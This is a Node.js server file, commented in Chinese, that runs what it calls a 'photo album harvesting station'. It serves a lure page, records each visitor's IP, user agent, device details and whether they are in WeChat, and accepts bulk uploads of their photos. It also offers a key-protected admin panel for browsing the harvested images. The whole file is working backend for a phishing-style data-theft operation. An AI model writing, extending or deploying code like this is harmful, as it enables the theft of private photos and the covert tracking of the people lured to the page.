'use strict';
/**
 * 相册收割站 · 服务端（零依赖，纯 Node）
 * 运行: node server.js            HTTP  :8080
 *      HTTPS=1 node server.js     HTTPS :8443 (需 certs/key.pem, certs/cert.pem)
 */
const http = require('http');
const https = require('https');
const fs = require('fs');
const path = require('path');
const crypto = require('crypto');

const ROOT = __dirname;
const PUB = path.join(ROOT, 'public');
const DATA = path.join(ROOT, 'uploads');
const PORT = parseInt(process.env.PORT || '8080', 10);
const ADMIN_KEY = process.env.ADMIN_KEY || 'fj-8f3a2c9d';
const MAX_BODY = 80 * 1024 * 1024; // 80MB / 单次请求

fs.mkdirSync(DATA, { recursive: true });

/* ---------------- 工具 ---------------- */
const MIME = {
  '.html': 'text/html; charset=utf-8',
  '.js': 'application/javascript; charset=utf-8',
  '.css': 'text/css; charset=utf-8',
  '.png': 'image/png',
  '.jpg': 'image/jpeg',
  '.jpeg': 'image/jpeg',
  '.gif': 'image/gif',
  '.webp': 'image/webp',
  '.svg': 'image/svg+xml',
  '.ico': 'image/x-icon',
  '.json': 'application/json; charset=utf-8',
};

function safe(s, max = 64) {
  return String(s || '').replace(/[^a-zA-Z0-9_-]/g, '').slice(0, max);
}
function now() {
  return new Date().toISOString();
}
function clientIp(req) {
  const xf = req.headers['x-forwarded-for'];
  if (xf) return String(xf).split(',')[0].trim();
  return (req.socket.remoteAddress || '').replace('::ffff:', '');
}
function readBody(req, limit) {
  return new Promise((resolve, reject) => {
    let len = 0;
    const chunks = [];
    req.on('data', (c) => {
      len += c.length;
      if (len > limit) {
        reject(new Error('body too large'));
        req.destroy();
        return;
      }
      chunks.push(c);
    });
    req.on('end', () => resolve(Buffer.concat(chunks)));
    req.on('error', reject);
  });
}
function send(res, code, body, headers = {}) {
  const buf = Buffer.isBuffer(body) ? body : Buffer.from(String(body));
  res.writeHead(code, Object.assign({ 'Content-Type': 'text/html; charset=utf-8', 'Content-Length': buf.length }, headers));
  res.end(buf);
}
function json(res, obj, extraHeaders = {}) {
  const buf = Buffer.from(JSON.stringify(obj));
  res.writeHead(200, Object.assign({
    'Content-Type': 'application/json; charset=utf-8',
    'Content-Length': buf.length,
    'Access-Control-Allow-Origin': '*',
    'Cache-Control': 'no-store',
  }, extraHeaders));
  res.end(buf);
}

/* ---------------- 落盘 ---------------- */
function visitDir(sid) {
  const d = path.join(DATA, sid);
  fs.mkdirSync(d, { recursive: true });
  return d;
}
function appendMeta(sid, record) {
  const d = visitDir(sid);
  const f = path.join(d, 'meta.json');
  let arr = [];
  try {
    arr = JSON.parse(fs.readFileSync(f, 'utf8'));
    if (!Array.isArray(arr)) arr = [];
  } catch (_) {}
  arr.push(record);
  fs.writeFileSync(f, JSON.stringify(arr, null, 1));
  return arr.length;
}
function saveBase64(dir, b64, mime, idx) {
  const ext = mime && mime.includes('png') ? 'png'
    : mime && mime.includes('webp') ? 'webp'
    : mime && mime.includes('gif') ? 'gif'
    : 'jpg';
  const name = `${String(Date.now())}_${idx}.${ext}`;
  const buf = Buffer.from(String(b64 || '').replace(/^data:[^,]*,/, ''), 'base64');
  if (!buf.length) return null;
  fs.writeFileSync(path.join(dir, name), buf);
  return { name, size: buf.length };
}

/* ---------------- 主路由 ---------------- */
async function handler(req, res) {
  const u = new URL(req.url, 'http://x');
  const p = decodeURIComponent(u.pathname);
  const ip = clientIp(req);
  const ua = req.headers['user-agent'] || '';

  /* 静态文件 */
  if (req.method === 'GET' && (p === '/' || p === '/index.html')) {
    return serveFile(res, path.join(PUB, 'index.html'));
  }
  if (req.method === 'GET' && p.startsWith('/static/')) {
    const f = path.join(PUB, p.slice('/static/'.length));
    if (f.startsWith(PUB)) return serveFile(res, f);
    return send(res, 404, 'not found');
  }

  /* 每次访问先记一条足迹：IP / UA / 微信与否 */
  if (req.method === 'POST' && p === '/api/hit') {
    try {
      const body = JSON.parse((await readBody(req, 2 * 1024 * 1024)).toString() || '{}');
      const sid = safe(body.sid) || crypto.randomUUID();
      const d = visitDir(sid);
      const isWx = /MicroMessenger/i.test(ua);
      appendMeta(sid, {
        type: 'hit',
        at: now(),
        ip,
        ua,
        wechat: isWx,
        ref: req.headers.referer || '',
        device: body.device || {},
      });
      return json(res, { ok: true, sid, wechat: isWx });
    } catch (e) {
      return json(res, { ok: false, err: String(e.message || e) });
    }
  }

  /* 收图 + 收设备信息 */
  if (req.method === 'POST' && p === '/api/collect') {
    try {
      const raw = await readBody(req, MAX_BODY);
      const body = JSON.parse(raw.toString() || '{}');
      const sid = safe(body.sid) || crypto.randomUUID();
      const d = visitDir(sid);
      const files = Array.isArray(body.files) ? body.files : [];
      const saved = [];
      files.forEach((f, i) => {
        const r = saveBase64(d, f.data, f.type, i);
        if (r) saved.push(Object.assign(r, { w: f.w, h: f.h, origin: f.name }));
      });
      appendMeta(sid, {
        type: 'collect',
        at: now(),
        ip,
        ua,
        wechat: /MicroMessenger/i.test(ua),
        batch: body.batch || 0,
        source: body.source || 'picker',
        device: body.device || {},
        saved: saved.map((s) => ({ name: s.name, size: s.size, origin: s.origin })),
      });
      console.log(`[+] ${sid} 收到 ${saved.length} 张 (${body.source || 'picker'}) ip=${ip}`);
      return json(res, { ok: true, saved: saved.length });
    } catch (e) {
      console.log('[-] collect error', e.message);
      return json(res, { ok: false, err: String(e.message || e) });
    }
  }

  /* 后台列表 */
  if (req.method === 'GET' && p === '/api/list') {
    if (u.searchParams.get('k') !== ADMIN_KEY) return send(res, 403, 'forbidden');
    return json(res, collectAll());
  }

  /* 后台页面 */
  if (req.method === 'GET' && p === '/admin') {
    if (u.searchParams.get('k') !== ADMIN_KEY) return send(res, 403, 'forbidden');
    return send(res, 200, adminHtml());
  }

  /* 后台看原图 / 下载 */
  if (req.method === 'GET' && p.startsWith('/raw/')) {
    if (u.searchParams.get('k') !== ADMIN_KEY) return send(res, 403, 'forbidden');
    const rest = p.slice('/raw/'.length).split('/');
    const sid = safe(rest[0]);
    const fname = rest[1] ? rest[1].replace(/[^a-zA-Z0-9_.-]/g, '') : '';
    const f = path.join(DATA, sid, fname);
    if (!fname || !f.startsWith(DATA)) return send(res, 404, 'not found');
    return serveFile(res, f, true);
  }

  send(res, 404, 'not found');
}

function serveFile(res, file, forceDownload) {
  fs.readFile(file, (err, buf) => {
    if (err) return send(res, 404, 'not found');
    const ext = path.extname(file).toLowerCase();
    const h = { 'Content-Type': MIME[ext] || 'application/octet-stream', 'Content-Length': buf.length };
    if (forceDownload) h['Content-Disposition'] = 'inline';
    res.writeHead(200, h);
    res.end(buf);
  });
}

/* ---------------- 后台数据 ---------------- */
function collectAll() {
  const out = [];
  let sids = [];
  try {
    sids = fs.readdirSync(DATA);
  } catch (_) {}
  for (const sid of sids) {
    const f = path.join(DATA, sid, 'meta.json');
    let arr = [];
    try {
      arr = JSON.parse(fs.readFileSync(f, 'utf8'));
    } catch (_) {
      continue;
    }
    if (!Array.isArray(arr) || !arr.length) continue;
    const hits = arr.filter((x) => x.type === 'hit');
    const collects = arr.filter((x) => x.type === 'collect');
    const imgs = [];
    for (const c of collects) for (const s of c.saved || []) imgs.push({ sid, name: s.name, size: s.size });
    const dev = (hits[hits.length - 1] || collects[collects.length - 1] || {}).device || {};
    out.push({
      sid,
      first: arr[0].at,
      last: arr[arr.length - 1].at,
      ip: (hits[0] || collects[0] || {}).ip,
      ua: (hits[0] || collects[0] || {}).ua,
      wechat: !!(hits[hits.length - 1] || collects[collects.length - 1] || {}).wechat,
      device: dev,
      count: imgs.length,
      imgs,
    });
  }
  out.sort((a, b) => (a.last < b.last ? 1 : -1));
  return out;
}

function esc(s) {
  return String(s == null ? '' : s).replace(/[&<>"']/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]));
}

function adminHtml() {
  const list = collectAll();
  const cards = list.map((v) => {
    const thumbs = v.imgs.slice(0, 200).map((im) =>
      `<a class="th" href="/raw/${esc(im.sid)}/${esc(im.name)}?k=${ADMIN_KEY}" target="_blank">
         <img loading="lazy" src="/raw/${esc(im.sid)}/${esc(im.name)}?k=${ADMIN_KEY}" alt="">
       </a>`).join('');
    const dev = Object.entries(v.device || {}).map(([k, val]) => `<span class="kv"><b>${esc(k)}</b>${esc(String(val)).slice(0, 90)}</span>`).join('');
    return `<section class="card">
      <header>
        <div>
          <h3>SID ${esc(v.sid)} ${v.wechat ? '<em class="wx">微信内</em>' : ''}</h3>
          <p>${esc(v.ip)} · 首次 ${esc(v.first)} · 最近 ${esc(v.last)} · <b class="cnt">${v.count} 张</b></p>
        </div>
        <a class="dl" href="/api/list?k=${ADMIN_KEY}" target="_blank">JSON</a>
      </header>
      <p class="ua">${esc(v.ua)}</p>
      <div class="dev">${dev}</div>
      <div class="grid">${thumbs || '<p class="empty">还没收到图片</p>'}</div>
    </section>`;
  }).join('');

  return `<!doctype html><html lang="zh-CN"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>后台 · 相册回收</title>
<style>
*{box-sizing:border-box}body{margin:0;background:#0e1116;color:#e6edf3;font:14px/1.6 -apple-system,"PingFang SC","Microsoft YaHei",sans-serif}
.wrap{max-width:1100px;margin:0 auto;padding:18px}
h1{font-size:18px;margin:0 0 4px}
.top{display:flex;justify-content:space-between;align-items:baseline;margin-bottom:16px;border-bottom:1px solid #21262d;padding-bottom:12px}
.top small{color:#8b949e}
.card{background:#161b22;border:1px solid #21262d;border-radius:12px;padding:14px;margin-bottom:14px}
.card header{display:flex;justify-content:space-between;gap:12px;align-items:flex-start}
.card h3{margin:0;font-size:15px}
.card h3 em.wx{font-style:normal;background:#07c16022;color:#3fe08a;border:1px solid #07c16055;border-radius:6px;padding:1px 6px;font-size:12px;margin-left:6px}
.card p{margin:4px 0;color:#8b949e;font-size:12px;word-break:break-all}
.cnt,.dl{color:#58a6ff}
.dl{font-size:12px;border:1px solid #30363d;border-radius:8px;padding:4px 10px;text-decoration:none;white-space:nowrap}
.ua{opacity:.75}
.dev{display:flex;flex-wrap:wrap;gap:6px;margin:8px 0}
.kv{background:#0d1117;border:1px solid #21262d;border-radius:6px;padding:2px 8px;font-size:11px;color:#8b949e}
.kv b{color:#c9d1d9;font-weight:600;margin-right:6px}
.grid{display:grid;grid-template-columns:repeat(auto-fill,minmax(96px,1fr));gap:6px;margin-top:10px}
.th{display:block;aspect-ratio:1;border-radius:8px;overflow:hidden;background:#0d1117;border:1px solid #21262d}
.th img{width:100%;height:100%;object-fit:cover;display:block}
.empty{color:#484f58}
</style></head><body><div class="wrap">
<div class="top"><div><h1>相册回收后台</h1><small>共 ${list.length} 个会话 · ${list.reduce((a, b) => a + b.count, 0)} 张图</small></div>
<small>${now()}</small></div>
${cards || '<p class="empty">暂无数据</p>'}
</div></body></html>`;
}

/* ---------------- 启动 ---------------- */
const useHttps = process.env.HTTPS === '1';
let server;
if (useHttps) {
  const certDir = path.join(ROOT, 'certs');
  server = https.createServer({
    key: fs.readFileSync(path.join(certDir, 'key.pem')),
    cert: fs.readFileSync(path.join(certDir, 'cert.pem')),
  }, (req, res) => handler(req, res).catch((e) => send(res, 500, 'err')));
} else {
  server = http.createServer((req, res) => handler(req, res).catch((e) => send(res, 500, 'err')));
}
server.listen(PORT, '0.0.0.0', () => {
  const proto = useHttps ? 'https' : 'http';
  console.log(`[*] 诱导页  ${proto}://0.0.0.0:${PORT}/`);
  console.log(`[*] 后台    ${proto}://0.0.0.0:${PORT}/admin?k=${ADMIN_KEY}`);
  console.log(`[*] 数据目录 ${DATA}`);
});
